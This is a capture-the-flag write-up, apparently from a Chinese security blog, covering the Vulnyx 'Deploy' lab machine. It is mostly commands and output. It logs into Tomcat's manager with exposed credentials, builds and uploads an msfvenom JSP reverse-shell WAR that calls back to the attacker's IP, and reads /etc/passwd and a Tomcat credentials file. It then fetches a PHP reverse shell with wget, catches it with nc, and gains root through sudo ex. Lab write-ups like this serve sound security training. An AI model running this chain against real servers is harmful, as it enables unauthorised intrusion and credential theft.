---
date: 2024-11-22T00:11:05+08:00
title : 'Vulnyx-Deploy'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sV -O -sC -p 22,80,8080 192.168.31.165 -o nmapscan/nmap_tcp
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-21 11:13 EST
Nmap scan report for deploy (192.168.31.165)
Host is up (0.0011s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp   open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.56 (Debian)
8080/tcp open  http    Apache Tomcat
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Apache Tomcat
MAC Address: 08:00:27:62:25:DC (Oracle VirtualBox virtual NIC)
```

gobuster 80端口没有任何收获

访问8080

点击manager webapp之后要求我们验证身份，我们取消后

可以看到用户名密码直接暴露了

```text
<user username="tomcat" password="s3cret" roles="manager-gui"/>
```

成功登录

发现可以上传

```text
$ msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.31.230 LPORT=4444 -f war > shell.war
Payload size: 1094 bytes
Final size of war file: 1094 bytes
```

上传到tomcat服务器上

```text
$ msfconsole
msf6 payload(java/jsp_shell_reverse_tcp) > exploit
```

之后点击/shell

```text
[*] Starting interaction with 1...
[*] Payload Handler Started as Job 0
[*] Started reverse TCP handler on 192.168.31.230:4444
[*] Command shell session 1 opened (192.168.31.230:4444 -> 192.168.31.165:46232) at 2024-11-21 12:10:25 -0500

msf6 payload(java/jsp_shell_reverse_tcp) > sessions 1
id
uid=998(tomcat) gid=998(tomcat) grupos=998(tomcat)

tomcat@MiWiFi-RD04-srv:/var/lib/tomcat9$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
toor:x:1000:1000:toor,,,:/home/toor:/bin/bash
sa:x:1001:1001::/home/sa:/usr/bin/bash

tomcat@MiWiFi-RD04-srv:/var/lib/tomcat9$ cat /etc/tomcat9/tomcat-users.xml
cat /etc/tomcat9/tomcat-users.xml
<?xml version="1.0" encoding="UTF-8"?>

<tomcat-users xmlns="http://tomcat.apache.org/xml"
              xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
              xsi:schemaLocation="http://tomcat.apache.org/xml tomcat-users.xsd"
              version="1.0">
  <user username="tomcat" password="s3cret" roles="manager-gui"/>
  <!-- <user username="sa" password="salala!!" roles="manager-gui"/> -->
</tomcat-users>

$ ssh sa@192.168.31.165
Linux MiWiFi-RD04-srv 5.10.0-22-amd64 #1 SMP Debian 5.10.178-3 (2023-04-22) x86_64
sa@MiWiFi-RD04-srv:~$ id
uid=1001(sa) gid=1001(sa) grupos=1001(sa)


sa@MiWiFi-RD04-srv:~$ find / -writable 2>/dev/null | grep -v -i -E 'proc|sys|dev|run'
/var/www
/var/www/html
/var/www/html/index.html

sa@MiWiFi-RD04-srv:~$ ps -ef
UID          PID    PPID  C STIME TTY          TIME CMD
root         391       1  0 17:11 ?        00:00:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups
root         431       1  0 17:11 ?        00:00:00 /usr/sbin/apache2 -k start
toor         507     431  0 17:11 ?        00:00:07 /usr/sbin/apache2 -k start
toor         508     431  0 17:11 ?        00:00:07 /usr/sbin/apache2 -k start

sa@MiWiFi-RD04-srv:~$ cd /var/www/html
sa@MiWiFi-RD04-srv:/var/www/html$ wget http://192.168.31.230/1.php
```

访问 http://192.168.31.165/1.php

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.165] 33280
Linux MiWiFi-RD04-srv 5.10.0-22-amd64 #1 SMP Debian 5.10.178-3 (2023-04-22) x86_64 GNU/Linux
 18:26:10 up  1:14,  1 user,  load average: 0.00, 0.01, 0.08
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
sa       pts/1    192.168.31.230   18:19   17.00s  0.03s  0.03s -bash
uid=1000(toor) gid=1000(toor) groups=1000(toor)
/bin/sh: 0: can't access tty; job control turned off
$

toor@MiWiFi-RD04-srv:/$ id
id
uid=1000(toor) gid=1000(toor) groups=1000(toor)

toor@MiWiFi-RD04-srv:/$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for toor on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User toor may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/ex

sudo ex
!/bin/sh

# id
uid=0(root) gid=0(root) groups=0(root)

root@MiWiFi-RD04-srv:~# cat /home/toor/user.txt root.txt
d9bad39df709796d0eccb92a55f85e73
0cb08f37a8e40c3e09a96e9e43b51750
```
